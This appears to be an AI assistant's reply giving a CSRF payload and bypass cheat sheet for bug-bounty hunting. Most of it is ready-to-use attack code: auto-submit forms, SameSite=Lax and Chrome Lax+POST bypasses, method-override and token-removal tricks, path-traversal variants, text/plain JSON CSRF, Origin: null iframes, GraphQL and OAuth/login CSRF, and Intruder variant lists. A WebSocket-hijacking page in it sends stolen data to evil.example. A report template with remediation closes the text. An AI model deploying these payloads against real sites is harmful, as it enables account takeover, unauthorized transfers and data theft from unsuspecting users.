Here is the **CSRF payload and bypass reference** in English, using the same grouped plain-text format as the previous lists. Replace `TARGET`, `evil.example`, and `ATTACKER_TOKEN` with your own values.

**Core rule (before any payload): curl is not a browser.** `curl` ignores `SameSite=Lax/Strict` and sends cookies anyway; `application/json` does not trigger a preflight in `curl` but does in a browser. **A CSRF finding is only real when a browser PoC from a different origin successfully changes state.** Seeing a 200 in `curl` on a `SameSite=Lax` POST endpoint is a **false positive** — the browser will block the cookie.

---

## 1. Basic PoC — Auto-Submit Form and GET Navigation (Baseline)

Used to confirm an endpoint accepts cross-site requests with no CSRF token or SameSite protection.

**POST auto-submit form (most basic template):**

```html
<html>
<body onload="document.getElementById('f').submit()">
<form id="f" action="https://TARGET/account/email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.example">
</form>
</body>
</html>
```

**Minimal version:**

```html
<form action="https://TARGET/account/email" method="POST" id="f">
  <input name="email" value="attacker@evil.example">
</form>
<script>f.submit()</script>
```

**GET state change (no form needed):**

```html
<img src="https://TARGET/account/delete?id=1">
```

```html
<script>document.location = "https://TARGET/transfer?amount=1000&recipient=attacker"</script>
```

```html
<meta http-equiv="refresh" content="0;url=https://TARGET/api/action?param=evil">
```

Source: TORCH payload docs (basic PoC and GET rows); payloadplayground (auto-submit form and GET navigation examples).

---

## 2. SameSite=Lax Bypass — The Main Battleground in Modern Bug Bounty

`SameSite=Lax` blocks **cross-site POST** but still sends cookies on **top-level navigation GET**. Bypasses exploit this asymmetry.

### 2a. GET state change (most direct, Easy)

If the endpoint accepts GET and changes state, use `<img>` or `location` to trigger top-level navigation:

```html
<img src="https://TARGET/endpoint?action=delete&id=1">
```

```html
<script>document.location = "https://TARGET/endpoint?_method=POST&email=attacker@evil.example"</script>
```

**Requirement:** a state-changing GET endpoint exists. This is the PortSwigger "CSRF with GET-based action" lab scenario.

### 2b. Method Override — Turning GET into POST/PUT/DELETE

Many frameworks (Laravel, Rails, Symfony, Express, CakePHP) accept `_method` or `X-HTTP-Method-Override`. The browser sees a GET (Lax cookie is sent), but the application processes it as POST/PUT/DELETE.

**Query-parameter form (triggered by GET navigation):**

```html
<script>
document.location = "https://TARGET/transfer?amount=1000&recipient=attacker&_method=POST";
</script>
```

```html
<script>
document.location = "https://TARGET/api/resource?_method=DELETE&id=1";
</script>
```

```html
<script>
document.location = "https://TARGET/api/resource?_method=PUT&email=attacker@evil.example";
</script>
```

**Form + hidden field form (POST with override):**

```html
<form action="https://TARGET/resource" method="POST">
  <input type="hidden" name="_method" value="DELETE">
</form>
```

**Laravel / Rails specific variants:**

```html
<script>
document.location = "https://TARGET/transfer?amount=1000&recipient=attacker&_method=POST";
</script>
```

```html
<script>
document.location = "https://TARGET/resource?_method=PATCH&email=attacker@evil.example";
</script>
```

Source: payloadplayground "SameSite=Lax Bypass via Method Override"; redcat Laravel `_method` and `X-HTTP-Method-Override` table; HackTricks `?_method=PUT` example.

### 2c. Chrome "Lax+POST" 2-Minute Window

Chrome has a 2-minute exception for **newly set cookies without an explicit SameSite attribute**: within those 2 minutes, cross-site POST still sends the cookie. If you can **first trigger a request that sets/refreshes the cookie** in the victim's browser (logout/login, or any `Set-Cookie` response), then submit the POST within 2 minutes, Lax protection may be bypassed.

**Two-step chain (PortSwigger / TORCH pattern):**

```html
<script>
// Step 1: trigger a request that resets/sets the session cookie
let w = window.open("https://TARGET/logout", "");
setTimeout(function() {
  w.close();
  // Step 2: within 2 minutes, submit the POST form
  document.getElementById("bank").submit();
}, 2000);
</script>
```

With auto-submit form:

```html
<form id="bank" action="https://TARGET/transfer" method="POST">
  <input name="amount" value="1000">
  <input name="recipient" value="attacker">
</form>
```

**Key point:** step 1 must **refresh the cookie's age** (logout/login/any Set-Cookie response), not just visit a page. This window is Chrome-specific behavior and does not apply to Firefox/Safari.

### 2d. Sibling Subdomain Bypass — Argo CD Pattern

`SameSite` "site" means the **registrable domain (eTLD+1)**, not the origin. If an attacker can place content on `marketing.victim.com` (XSS, HTML upload, open redirect), then requests to `argocd.internal.victim.com` are **same-site**, and the Lax cookie is sent. This is the core of Argo CD CVE-2024-22424 ($4,660).

**Argo CD public PoC (XHR + `text/plain` JSON):**

```javascript
var xhr = new XMLHttpRequest();
xhr.open('POST', 'https://argocd.internal.victim.com/api/v1/applications');
xhr.setRequestHeader('Content-Type', 'text/plain');
xhr.withCredentials = true;
xhr.send('{"apiVersion":"argoproj.io/v1alpha1","kind":"Application","metadata":{"name":"test-app1"},"spec":{"destination":{"name":"","namespace":"default","server":"https://kubernetes.default.svc"},"source":{"path":"argotest1","repoURL":"https://github.com/attacker/repo","targetRevision":"HEAD"},"sources":[],"project":"default","syncPolicy":{"automated":{"prune":false,"selfHeal":false}}}}');
```

**Requirement:** you need write access to HTML/JS on a subdomain under the same parent domain. If there is no XSS, an open redirect or an HTML-upload subdomain can serve as the "content host." **Without control of a sibling subdomain, this bypass does not apply.**

---

## 3. CSRF Token Bypass — By Weak Implementation Class

Having a token does not mean it works. The following target **validation logic gaps**, not the token itself.

### 3a. Remove the token entirely

Many applications only validate the token **when it is present**. Delete the parameter:

```text
Original:  POST /change-email  csrf_token=abc123&email=victim@target
Modified:  POST /change-email  email=attacker@evil.example
```

### 3b. Empty token / empty value

```text
csrf_token=
csrf_token=
authenticity_token=
_token=
```

### 3c. Use the attacker's own valid token (token not bound to session)

If the token is not bound to the user session, the attacker obtains a legitimate token from their own account and uses it in the victim's browser:

```html
<form action="https://TARGET/change-email" method="POST">
  <input name="csrf_token" value="ATTACKER_OWN_VALID_TOKEN">
  <input name="email" value="attacker@evil.example">
</form>
```

**RomM CVE-2025-65027 pattern:** the CSRF token was not bound to the session; the attacker overwrote the victim's `romm_csrftoken` cookie with their own token, then sent the request.

### 3d. Reuse old token / cross-user token

```text
csrf_token=OLD_TOKEN_FROM_PREVIOUS_SESSION
csrf_token=TOKEN_FROM_ANOTHER_USER
```

### 3e. Method switch: token checked only on POST, change to GET

If token validation only covers POST while the state change also accepts GET:

```html
<img src="https://TARGET/change-email?email=attacker@evil.example">
```

### 3f. Path traversal to bypass token check (GitHub Enterprise CVE-2022-23732 pattern, $10k)

Use path traversal to reach the same endpoint while **skipping the CSRF middleware**:

```text
POST /api/v3/../../../../api/v3/user/emails
POST /api/v3/%2e%2e/%2e%2e/api/v3/user/emails
```

Variants:

```text
POST /api/v3/..%2f..%2fapi/v3/user/emails
POST /api/v3/%252e%252e/%252e%252e/api/v3/user/emails
```

**Principle:** the CSRF middleware matches by path prefix; the normalized path hits the controller, but the middleware sees the raw path outside its coverage.

### 3g. Token in URL, leaked via Referer

If the token appears in a URL (e.g., `?csrf_token=...`) and the page loads third-party resources (analytics, CDN, ads), the token may leak via `Referer`. This is not a direct bypass but a **recon direction**: check historical responses and Referer headers.

---

## 4. Content-Type / JSON CSRF — The `text/plain` Trick

JSON endpoints are not automatically CSRF-immune. **The key question is whether the server accepts `text/plain`, `application/x-www-form-urlencoded`, or `multipart/form-data` as a JSON carrier.** If it does, the browser can send a "simple request" **without triggering a CORS preflight**.

### 4a. `text/plain` form — constructing valid JSON body

```html
<form action="https://TARGET/api/change-email" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.example","x":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```

The server receives:

```json
{"email":"attacker@evil.example","x":""}
```

The `x` field absorbs the trailing garbage so the JSON remains valid.

### 4b. `application/x-www-form-urlencoded` — if the server parses loosely

```html
<form action="https://TARGET/api/change-email" method="POST"
      enctype="application/x-www-form-urlencoded">
  <input name='{"email":"attacker@evil.example"}' value="">
</form>
```

### 4c. Fetch + `text/plain` (Argo CD / TikTok pattern)

```javascript
fetch("https://TARGET/api/change-email", {
  method: "POST",
  credentials: "include",
  headers: {"Content-Type": "text/plain"},
  body: JSON.stringify({email: "attacker@evil.example"})
});
```

TikTok's JSON-CSRF via `text/plain` on email-change earned $500; the same pattern in Argo CD led to Kubernetes cluster compromise.

### 4d. Detection checklist

- Does the endpoint accept `Content-Type: text/plain`?
- Does the endpoint accept `application/x-www-form-urlencoded` and still parse JSON?
- Does the endpoint accept `multipart/form-data`?
- If it only accepts `application/json` and rejects other types, JSON CSRF does not apply.

---

## 5. Referer / Origin Header Check Bypass

Many applications only do **naive string checks** (contains/equals an expected value) rather than true same-origin enforcement.

### 5a. Missing Referer → fail-open

If the server allows requests when **Referer is missing**, use a `data:` URI, `about:blank`, `referrerpolicy="no-referrer"`, or a `meta referrer` to strip Referer:

```html
<meta name="referrer" content="no-referrer">
<form action="https://TARGET/action" method="POST">
  <input name="email" value="attacker@evil.example">
</form>
<script>document.forms[0].submit()</script>
```

The PortSwigger Lab solution uses exactly `<meta name="referrer" content="no-referrer">` to bypass the Referer check.

### 5b. `Origin: null` — sandboxed iframe / data URI

A `data:` URI iframe or `sandbox="allow-scripts"` iframe sends `Origin: null`. If the server accepts `null` as "trusted", the check is bypassed:

```html
<iframe sandbox="allow-scripts allow-forms allow-top-navigation"
  srcdoc="<form action='https://TARGET/action' method='POST'>
    <input name='email' value='attacker@evil.example'>
  </form>
  <script>document.forms[0].submit()</script>">
</iframe>
```

**Note:** do not add `allow-same-origin` to the sandbox, otherwise the origin will not be `null`.

### 5c. Subdomain string-match bypass

If the Referer check is `referer.includes("target.com")` or `startsWith("https://target.com")`:

```text
https://target.com.evil.example/poc
https://eviltarget.com/poc
https://evil-target.com/poc
```

**TikTok's Origin-omission bypass ($2,500)** falls into this class: it abuses server logic that allows requests when Origin is missing/omitted, not direct Origin forgery.

### 5d. Raw HTTP client to confirm the check logic (not the final PoC)

If the app only does string checks, you can use `curl` or Burp Repeater to set `Origin` and **confirm the check exists and its expected value**, but this is **not the final PoC**. The final report must deliver the exploit from an attacker page in a real browser:

```text
POST /profile HTTP/1.1
Origin: https://a-domain-the-app-treats-as-trusted.example
Cookie: <authenticated session>
username=csrf_poc
```

---

## 6. Method Override and Framework-Specific Payloads

### 6a. Generic `_method` / `X-HTTP-Method-Override`

```html
<script>
document.location = "https://TARGET/api/resource?_method=DELETE";
</script>
```

```html
<script>
document.location = "https://TARGET/api/resource?_method=PUT&email=attacker@evil.example";
</script>
```

```html
<form action="https://TARGET/api/resource" method="POST">
  <input type="hidden" name="_method" value="PATCH">
  <input name="email" value="attacker@evil.example">
</form>
```

### 6b. Laravel-specific

Laravel supports both `_method` and `X-HTTP-Method-Override`. The CSRF middleware usually only enforces the token on POST; if method override turns POST into DELETE/PUT and the middleware does not cover the **effective method**, it may bypass:

```html
<script>
document.location = "https://TARGET/transfer?amount=1000&_method=POST";
</script>
```

```html
<script>
document.location = "https://TARGET/resource?_method=DELETE&id=1";
</script>
```

### 6c. Rails / Symfony / Express

Same `_method` semantics; Express's `method-override` middleware reads `X-HTTP-Method-Override` or `_method`.

### 6d. Clickjacking chain (if no frame protection)

If the state-changing endpoint cannot be CSRFed directly but can be framed, use clickjacking to make the victim click:

```html
<style>iframe{opacity:0;position:absolute;top:0;left:0;width:100%;height:100%}</style>
<iframe src="https://TARGET/account/settings"></iframe>
```

---

## 7. GraphQL CSRF — GET Mutation

The GraphQL spec allows GET queries; **if the server also allows mutations via GET**, it is CSRF. GitLab's GraphQL mutations-via-GET report earned $3,370.

**GET mutation PoC:**

```html
<img src='https://TARGET/api/graphql?query=mutation{changeEmail(input:{email:"attacker@evil.example"}){user{email}}}'>
```

**URL-encoded version:**

```text
https://TARGET/api/graphql?query=mutation%7BchangeEmail(input%3A%7Bemail%3A%22attacker%40evil.example%22%7D)%7Buser%7Bemail%7D%7D%7D
```

**Detection method:** record initial state, confirm the effect via POST, then repeat the same mutation via GET. If GET returns 200 and the state changes, CSRF applies.

---

## 8. WebSocket CSRF — CSWSH (Cross-Site WebSocket Hijacking)

If the WebSocket handshake **relies only on cookie authentication** and **does not validate `Origin`**, an attacker page can open a WebSocket to the target and the browser automatically attaches the victim's cookie.

**Attacker page:**

```html
<script>
var ws = new WebSocket("wss://TARGET/ws");
ws.onopen = function() {
  ws.send(JSON.stringify({action:"getData"}));
};
ws.onmessage = function(e) {
  fetch("https://evil.example/?d="+encodeURIComponent(e.data));
};
</script>
```

**Checklist:** does the handshake require a CSRF token or nonce? Is `Origin` strictly validated? Is `Sec-WebSocket-Key` bound to the session? If none, CSWSH applies.

---

## 9. OAuth / Login CSRF — State Parameter Flaws

### 9a. Missing / fixed / predictable State

If the OAuth `state` parameter is missing, fixed, predictable, or **not bound to the user session**, the attacker can initiate their own OAuth flow, capture `state` and `code`, then construct a callback URL to lure the victim, binding the victim's session to the attacker's OAuth account.

**Attacker flow:**

```text
1. Attacker initiates /authorize, captures code and state
2. Constructs: https://TARGET/callback?code=ATTACKER_CODE&state=ATTACKER_STATE
3. Sends to victim (or auto-submits a form)
```

**Auto-submit PoC:**

```html
<form action="https://TARGET/oauth/callback" method="POST">
  <input name="code" value="ATTACKER_AUTH_CODE">
  <input name="state" value="ATTACKER_STATE">
</form>
<script>document.forms[0].submit()</script>
```

### 9b. Empty State collision (CVE-2026-61687 pattern)

If the server does not reject a missing or empty `state` and compares against an empty value (`"" == ""` is true):

```text
https://TARGET/oauth/callback?code=ATTACKER_CODE
```

(omitting the `state` parameter) may pass validation and bind the victim to the attacker's account.

### 9c. Login CSRF

Log the victim into an **attacker-controlled account**, then capture the victim's activity/data in that account:

```html
<form action="https://TARGET/login" method="POST">
  <input name="username" value="attacker_account">
  <input name="password" value="attacker_password">
</form>
<script>document.forms[0].submit()</script>
```

---

## 10. Payload Structure from Real Bug Bounty Cases

### Case 1: DoD Account Takeover CSRF (HackerOne #2699029, High)

The `/account/profile/edit` endpoint had no CSRF protection at all. The PoC is a standard auto-submit form changing email/password:

```html
<html>
<body>
<form action="https://TARGET/account/profile/edit" method="POST">
  <input type="hidden" name="username" value="hacker" />
  <input type="hidden" name="password" value="" />
  <input type="hidden" name="cpassword" value="" />
  <input type="hidden" name="email" value="attacker@evil.example" />
  <input type="hidden" name="save" value="Save" />
</form>
<script>history.pushState('', '', '/'); document.forms[0].submit();</script>
</body>
</html>
```

### Case 2: RomM XSS→CSRF chain bypassing SameSite (CVE-2025-65027)

The attacker uploads an HTML file (XSS); when the victim opens it, the attacker's own CSRF token overwrites the victim's `romm_csrftoken` cookie, then `fetch` changes the password:

```javascript
const csrfToken = "<ATTACKER_CSRF_TOKEN>";
const targetURL = "<TARGET>";
document.cookie = `romm_csrftoken=${csrfToken}; path=/`;
fetch(targetURL + "/api/users/1", {
  method: 'PUT',
  credentials: 'include',
  headers: {'Content-Type': 'application/x-www-form-urlencoded', 'x-csrftoken': csrfToken},
  body: "password=Passw0rd"
});
```

**Core:** SameSite is bypassed by same-origin XSS; the token is not bound to the session, so the attacker's token is reusable.

### Case 3: Argo CD sibling-subdomain CSRF (CVE-2024-22424, $4,660)

XSS/content injection on `marketing.victim.com` + `text/plain` JSON POST to `argocd.internal.victim.com`. See section 2d for the PoC. **Key:** Argo CD **does not validate Content-Type**, so `text/plain` does not trigger a preflight.

---

## 11. Burp Intruder Variation Generation

CSRF "payloads" are more **templates + parameter variants** than standalone strings. Combine the following dimensions in Intruder to generate hundreds of requests.

**Dimension A — Method override parameter names:**

```text
_method
_method=POST
_method=PUT
_method=DELETE
_method=PATCH
X-HTTP-Method-Override: POST
X-HTTP-Method-Override: PUT
X-HTTP-Method-Override: DELETE
```

**Dimension B — Token bypass values:**

```text
(omit token entirely)
csrf_token=
authenticity_token=
_token=
csrf_token=ATTACKER_OWN_TOKEN
csrf_token=OLD_TOKEN
```

**Dimension C — Content-Type (Intruder Content-Type header or body encoding):**

```text
application/x-www-form-urlencoded
multipart/form-data
text/plain
```

**Dimension D — Origin / Referer:**

```text
Origin: https://evil.example
Origin: null
Origin: (omit)
Referer: https://evil.example/
Referer: (omit)
Referer: https://target.com.evil.example/
```

**Detection rules:** Grep - Match `email.*attacker`, `200 OK`, `Location:.*settings`, and **reproduce in a real browser**. Intruder results only identify candidate endpoints; final validation must use a browser PoC.

---

## 12. Final Report Template

**Title**
CSRF in `[endpoint]` leading to `[account takeover / email change / state modification]`

**Severity**
`[High / Critical]` — High for account takeover, email/password change, OAuth binding; Medium for plain state modification.

**Summary**
The endpoint at `[endpoint]` accepts cross-origin state-changing requests without a valid CSRF token or with a bypassable SameSite/Origin/Referer control. An attacker can force an authenticated victim to perform `[action]`.

**Affected Asset**
- URL: `https://[target]/[endpoint]`
- Method: `[POST / PUT / DELETE / GET-with-override]`
- Defense present: `[None / Token / SameSite=Lax / Referer check / JSON Content-Type]`
- Bypass used: `[GET navigation / _method override / text/plain JSON / token removal / sibling subdomain / Chrome Lax+POST window]`

**Steps to Reproduce**
1. Authenticate as a victim test user.
2. Host the PoC on an attacker-controlled origin (`evil.example`).
3. Visit the PoC in a **real browser** while authenticated.
4. Confirm the state change (`email` changed, password set, resource deleted).
5. If chained, show the second-order effect (ATO, cluster compromise, data exfiltration).

**Impact**
- Account takeover via email/password change.
- Unauthorized state modification (delete, transfer, permission change).
- OAuth account binding / login CSRF.
- Sibling-subdomain → internal service compromise (Argo CD pattern).

**Remediation**
- Enforce a **per-session, unpredictable CSRF token** on all state-changing methods, validated server-side.
- Set `SameSite=Lax` or `Strict` as defense-in-depth; do not rely on it alone.
- Validate `Origin`/`Referer` against an **exact allowlist**; reject missing headers rather than fail-open.
- Reject non-`application/json` bodies on JSON-only endpoints.
- Treat method-overridden effective methods as state-changing and enforce CSRF on the effective method.
- Protect WebSocket handshakes with Origin validation or token.

**References**
- PortSwigger Web Security Academy: CSRF labs (token validation, SameSite, Referer).
- `hunt-csrf` skill (15 public bug bounty reports, SameSite-era variants).
- HackerOne: #2699029, #2652603, #2326194 (Argo CD), TikTok JSON-CSRF.
- CVE-2024-22424 (Argo CD), CVE-2025-65027 (RomM), CVE-2022-23732 (GitHub Enterprise).

---

**Sources used for this reference**
`hunt-csrf/SKILL.md` (15+ public bug bounty reports, SameSite=Lax sibling-subdomain bypass, GraphQL GET mutation, Stripe/Argo CD/TikTok/GitHub Enterprise cases); TORCH `payloads/csrf.md` (basic PoC, token bypass, JSON text/plain, SameSite bypass, method override); payloadplayground CSRF Bypass Techniques (SameSite=Lax GET, method override, token removal/reuse); PortSwigger CSRF Labs (Referer no-referrer, token not bound to session); HackerOne disclosed reports (#2699029, #2652603, #2326194); RomM CVE-2025-65027 Exploit-DB.
